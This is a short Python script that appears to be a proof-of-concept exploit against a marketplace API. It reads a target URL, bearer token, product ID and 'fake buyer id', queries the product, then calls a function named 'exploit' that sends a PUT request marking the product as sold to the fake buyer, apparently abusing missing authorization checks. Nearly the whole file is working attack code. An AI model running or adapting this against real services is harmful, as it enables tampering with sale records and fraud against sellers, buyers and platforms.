import requests

B_url = input("enter a url ==> ")

token = input("enter a token :: ")
pid = input("enter a product id :: ")
fake_buyer_id = input("inter a buyer id :: ") 


def chack_status(B_url, pid , token):

     header = {
          "Authorization": f"Bearer {token}",
       "Content-Type": "application/json"
        }

     res =  requests.get(f"{B_url}/api/physical_product/public/information/{pid}",
                            headers=header
            )


     return res.json()


result = chack_status(B_url, pid, token)
print(result)


def exploit(B_url, pid, token, fake_buyer_id):

     header = {
          "Authorization": f"Bearer {token}",
       "Content-Type": "application/json"
        }

     query_params = {"id": pid}

     payload = {
        "isSold": True,
        "soldTo": fake_buyer_id
           }


     res = requests.put(f"{B_url}/api/physical_product/update",
        params=query_params,json=payload,
        headers=header
        )


     status = res.status_code
     print(status)
     print(res.text)
ex_result =  exploit(B_url, pid, token, fake_buyer_id)



print(ex_result)

